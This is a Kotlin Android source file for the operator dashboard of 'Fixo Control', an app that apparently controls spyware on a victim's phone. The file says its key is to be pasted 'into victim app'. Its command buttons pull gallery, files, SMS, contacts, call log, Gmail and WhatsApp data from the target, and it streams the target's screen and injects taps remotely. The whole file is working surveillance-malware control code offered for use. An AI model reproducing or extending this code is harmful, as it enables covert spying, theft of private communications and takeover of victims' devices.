package com.fixo.control

import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import androidx.compose.foundation.Image
import androidx.compose.foundation.background
import androidx.compose.foundation.clickable
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.Text
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.graphics.Brush
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.asImageBitmap
import androidx.compose.ui.layout.ContentScale
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.text.font.FontFamily
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import com.fixo.control.net.Net
import com.fixo.control.ui.*
import org.json.JSONObject

data class DeviceInfo(val model: String, val android: String, val online: Boolean)

@Composable
fun DashboardScreen(
    key: String,
    onOwner: () -> Unit,
    onLogout: () -> Unit
) {
    val ctx = LocalContext.current
    var online by remember { mutableStateOf(false) }
    var wsStatus by remember { mutableStateOf("ws: init") }
    var device by remember { mutableStateOf<DeviceInfo?>(null) }
    var dataText by remember { mutableStateOf("// waiting for data...") }
    var screenB64 by remember { mutableStateOf<String?>(null) }
    var screenOn by remember { mutableStateOf(false) }
    var tapX by remember { mutableStateOf("540") }
    var tapY by remember { mutableStateOf("1200") }

    val net = remember {
        Net(
            key = key,
            onMessage = { msg ->
                val type = msg.optString("type")
                when (type) {
                    "state" -> {
                        online = msg.optBoolean("online")
                        msg.optJSONObject("device")?.let {
                            device = DeviceInfo(it.optString("model"), it.optString("android"), true)
                        }
                    }
                    "client_online" -> online = true
                    "client_offline" -> online = false
                    "device_info" -> msg.optJSONObject("device")?.let {
                        device = DeviceInfo(it.optString("model"), it.optString("android"), true)
                    }
                    "screen" -> screenB64 = msg.optString("b64")
                    "gallery" -> dataText = formatData("gallery", msg.optJSONArray("data"))
                    "sms" -> dataText = formatData("sms", msg.optJSONArray("data"))
                    "contacts" -> dataText = formatData("contacts", msg.optJSONArray("data"))
                    "calllog" -> dataText = formatData("calllog", msg.optJSONArray("data"))
                    "files" -> dataText = formatData("files", msg.optJSONArray("data"))
                    "gmail" -> dataText = "gmail:\n${msg.optString("data").take(3000)}"
                    "whatsapp" -> dataText = "whatsapp:\n${msg.optString("data").take(3000)}"
                    else -> dataText = msg.toString(2).take(4000)
                }
            },
            onOpen = { online = true },
            onClose = { online = false },
            onStatus = { wsStatus = it }
        )
    }

    LaunchedEffect(key) { net.connect() }
    DisposableEffect(Unit) { onDispose { net.disconnect() } }

    Column(
        Modifier
            .fillMaxSize()
            .background(Brush.radialGradient(listOf(Color(0xFF3D0010), Color(0xFF1A0008), FixoColors.Bg)))
            .verticalScroll(rememberScrollState())
            .padding(18.dp)
    ) {
        Row(verticalAlignment = Alignment.CenterVertically) {
            ShieldLogo(Modifier.size(42.dp))
            Spacer(Modifier.width(12.dp))
            Column(Modifier.weight(1f)) {
                Text("Fixo Control", color = Color.White, fontSize = 20.sp, fontWeight = FontWeight.ExtraBold)
                Text("COMMAND CENTER", color = FixoColors.Red2, fontSize = 9.sp, letterSpacing = 4.sp)
                Text(wsStatus, color = Color(0xFFFFD600), fontSize = 10.sp)
            }
            Box(
                Modifier.clip(RoundedCornerShape(20.dp))
                    .background(if (online) FixoColors.GreenDim else Color(0x33FF1744))
                    .clickable { onOwner() }
                    .padding(horizontal = 10.dp, vertical = 6.dp)
            ) {
                Text(if (online) "ONLINE" else "OFFLINE",
                    color = if (online) FixoColors.Green else FixoColors.Red2,
                    fontSize = 10.sp, letterSpacing = 2.sp, fontWeight = FontWeight.Bold)
            }
        }

        Spacer(Modifier.height(16.dp))

        GlassCard(Modifier.fillMaxWidth()) {
            CardLabel("Your Key — paste into victim app")
            Row(verticalAlignment = Alignment.CenterVertically) {
                Text(
                    key,
                    color = FixoColors.Red2,
                    fontSize = 11.sp,
                    fontFamily = FontFamily.Monospace,
                    modifier = Modifier.weight(1f)
                )
                Box(
                    Modifier.clip(RoundedCornerShape(8.dp))
                        .background(Color(0x26FF1744))
                        .clickable {
                            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                            cm.setPrimaryClip(ClipData.newPlainText("key", key))
                        }
                        .padding(horizontal = 10.dp, vertical = 6.dp)
                ) { Text("COPY", color = FixoColors.Red2, fontSize = 11.sp, fontWeight = FontWeight.Bold) }
            }
        }

        Spacer(Modifier.height(12.dp))

        GlassCard(Modifier.fillMaxWidth()) {
            CardLabel("Device")
            val d = device
            if (d != null) {
                Row(verticalAlignment = Alignment.CenterVertically) {
                    Dot(online)
                    Spacer(Modifier.width(10.dp))
                    Column {
                        Text(d.model, color = Color.White, fontSize = 14.sp, fontWeight = FontWeight.Bold)
                        Text("Android ${d.android} • ${if (online) "online" else "offline"}",
                            color = Color(0x80FFFFFF), fontSize = 11.sp)
                    }
                }
            } else {
                Text("No device connected", color = Color(0x80FFFFFF), fontSize = 13.sp)
            }
        }

        Spacer(Modifier.height(12.dp))

        GlassCard(Modifier.fillMaxWidth()) {
            CardLabel("Commands")
            val cmds = listOf(
                "Gallery" to "gallery",
                "Files" to "files",
                "SMS" to "sms",
                "Contacts" to "contacts",
                "Call Log" to "calllog",
                "Gmail" to "gmail",
                "WhatsApp" to "whatsapp"
            )
            cmds.chunked(2).forEach { row ->
                Row(Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(8.dp)) {
                    row.forEach { (label, type) ->
                        CmdTile(label, Modifier.weight(1f)) {
                            net.send(JSONObject().put("type", type))
                            dataText = "> $type ..."
                        }
                    }
                    if (row.size == 1) Spacer(Modifier.weight(1f))
                }
                Spacer(Modifier.height(8.dp))
            }

            CmdTile(if (screenOn) "Screen Stop" else "Screen Start", Modifier.fillMaxWidth()) {
                screenOn = !screenOn
                net.send(JSONObject().put("type", if (screenOn) "screen_start" else "screen_stop"))
                if (!screenOn) screenB64 = null
            }
        }

        Spacer(Modifier.height(12.dp))

        GlassCard(Modifier.fillMaxWidth()) {
            CardLabel("Live Screen")
            Box(
                Modifier.fillMaxWidth()
                    .aspectRatio(9f / 19.5f)
                    .clip(RoundedCornerShape(16.dp))
                    .background(Color.Black),
                contentAlignment = Alignment.Center
            ) {
                val b64 = screenB64
                if (b64 != null) {
                    ScreenImage(b64)
                } else {
                    Text("No stream active", color = Color(0x55FFFFFF), fontSize = 12.sp, letterSpacing = 3.sp)
                }
            }
            Spacer(Modifier.height(10.dp))
            Row(verticalAlignment = Alignment.CenterVertically) {
                FixoInput(tapX, { tapX = it }, "x", Modifier.weight(1f))
                Spacer(Modifier.width(6.dp))
                FixoInput(tapY, { tapY = it }, "y", Modifier.weight(1f))
                Spacer(Modifier.width(6.dp))
                FixoButton("Tap") {
                    net.send(JSONObject().apply {
                        put("type", "tap")
                        put("x", tapX.toIntOrNull() ?: 0)
                        put("y", tapY.toIntOrNull() ?: 0)
                    })
                }
            }
        }

        Spacer(Modifier.height(12.dp))

        GlassCard(Modifier.fillMaxWidth()) {
            CardLabel("Data Feed")
            Text(dataText, color = Color(0xFFFFB3C1), fontSize = 11.sp,
                fontFamily = FontFamily.Monospace, lineHeight = 17.sp,
                modifier = Modifier.heightIn(max = 280.dp))
        }

        Spacer(Modifier.height(12.dp))
        Row(horizontalArrangement = Arrangement.spacedBy(8.dp)) {
            FixoButton("Owner", Modifier.weight(1f), ghost = true) { onOwner() }
            FixoButton("Logout", Modifier.weight(1f), ghost = true) { onLogout() }
        }

        Spacer(Modifier.height(20.dp))
    }
}

private fun formatData(type: String, arr: org.json.JSONArray?): String {
    if (arr == null) return "$type: no data"
    val sb = StringBuilder()
    sb.append("$type (${arr.length()} items)\n")
    for (i in 0 until minOf(arr.length(), 50)) {
        val o = arr.optJSONObject(i) ?: continue
        val keys = o.keys()
        sb.append("#${i + 1} ")
        while (keys.hasNext()) {
            val k = keys.next()
            val v = o.opt(k)?.toString() ?: ""
            if (k == "b64") sb.append("b64=${v.length}chars ")
            else sb.append("$k=${v.take(80)} ")
        }
        sb.append("\n")
    }
    return sb.toString()
}

@Composable
private fun CmdTile(label: String, modifier: Modifier = Modifier, onClick: () -> Unit) {
    Box(
        modifier
            .clip(RoundedCornerShape(14.dp))
            .background(Color(0x26FF1744))
            .clickable { onClick() }
            .padding(vertical = 14.dp),
        contentAlignment = Alignment.Center
    ) {
        Text(label, color = Color.White, fontSize = 13.sp, fontWeight = FontWeight.SemiBold)
    }
}

@Composable
fun ScreenImage(b64: String) {
    val bmp = remember(b64) {
        try {
            val bytes = android.util.Base64.decode(b64, android.util.Base64.DEFAULT)
            android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size)?.asImageBitmap()
        } catch (e: Exception) { null }
    }
    if (bmp != null) {
        Image(
            bitmap = bmp,
            contentDescription = "screen",
            modifier = Modifier.fillMaxSize(),
            contentScale = ContentScale.Fit
        )
    }
}
